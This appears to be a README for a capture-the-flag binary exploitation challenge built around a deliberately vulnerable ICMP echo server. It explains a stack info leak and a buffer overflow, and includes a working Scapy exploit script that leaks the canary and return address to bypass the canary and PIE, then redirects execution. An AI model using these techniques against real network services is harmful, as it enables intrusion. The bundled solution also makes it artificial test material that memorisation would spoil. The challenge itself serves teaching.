# PWN-2: ICMP Stack Overflow Challenge (Hard)

## Challenge Description

An ICMP echo server is running, but something seems off about how it handles packet sizes. Can you exploit it to get the flag?

**Hint:** The server trusts certain header fields a bit too much...

## Difficulty
Hard

## Category
PWN / Binary Exploitation

## Points
500 (suggested)

## Technical Details

### Vulnerabilities

1. **Information Leak**: The server uses the IP header's `tot_len` field to determine response size. By sending a small packet but claiming a large size, the response will include uninitialized stack data (canary, saved RBP, return addresses).

2. **Stack Buffer Overflow**: The server copies data based on `tot_len` into a fixed 128-byte stack buffer. Sending more data allows overwriting the stack canary, saved RBP, and return address.

### Security Mitigations Enabled
- Stack Canary (`-fstack-protector-all`)
- PIE (`-pie -fPIE`)
- Full RELRO (`-Wl,-z,relro,-z,now`)
- ASLR (kernel default)

### Exploitation Strategy

**Stage 1 - Information Leak:**
1. Craft ICMP packet with small actual data (~8 bytes)
2. Set IP header `tot_len` to claim larger size (~200 bytes)
3. Server responds with `claimed_size` bytes from stack buffer
4. Parse response to extract:
   - Stack canary (offset 128-136)
   - Saved RBP (offset 136-144) - for PIE base calculation
   - Return address (offset 144-152)

**Stage 2 - ROP Exploit:**
1. Calculate `win_function` address using leaked PIE base
2. Craft overflow payload:
   - 128 bytes padding
   - 8 bytes leaked canary
   - 8 bytes fake RBP
   - 8 bytes `win_function` address
3. Send packet with actual data size = payload size
4. Thread returns to `win_function`, printing flag

## Running the Challenge

```bash
cd pwn-2
docker-compose up --build -d
```

## Solution Tools Required

- Python 3 with Scapy (`pip install scapy`)
- Root/sudo access (for raw sockets)
- Binary analysis tools (objdump, readelf, gdb)

## Example Solution

```python
from scapy.all import *
import struct

TARGET = "challenge_ip"

# Stage 1: Leak canary and addresses
def leak():
    # Small data, big claimed size
    data = b"A" * 8
    fake_tot_len = 20 + 8 + 200  # IP + ICMP + 200 bytes
    
    pkt = IP(dst=TARGET, len=fake_tot_len)/ICMP()/Raw(load=data)
    resp = sr1(pkt, timeout=5)
    
    leaked = bytes(resp[Raw].load)
    canary = struct.unpack('<Q', leaked[128:136])[0]
    ret_addr = struct.unpack('<Q', leaked[144:152])[0]
    
    return canary, ret_addr

# Stage 2: Overflow and ROP
def exploit(canary, win_addr):
    payload = b"A" * 128                      # Buffer
    payload += struct.pack('<Q', canary)      # Canary
    payload += struct.pack('<Q', 0x41414141)  # Fake RBP
    payload += struct.pack('<Q', win_addr)    # win_function
    
    fake_tot_len = 20 + 8 + len(payload)
    pkt = IP(dst=TARGET, len=fake_tot_len)/ICMP()/Raw(load=payload)
    send(pkt)

canary, ret = leak()
# Calculate win_addr from ret and binary analysis
# win_addr = pie_base + win_offset
exploit(canary, win_addr)
```

## Files

- `icmp_server.c` - Vulnerable server source code
- `Dockerfile` - Build configuration with security flags
- `docker-compose.yml` - Container orchestration
- `exploit.py` - Example exploit script
- `flag.txt` - The flag

## Author Notes

The challenge requires understanding of:
- Raw socket programming
- IP/ICMP protocol structure
- Stack buffer overflows
- Stack canary bypass via info leak
- PIE bypass via address leak
- Basic ROP (return to win function)

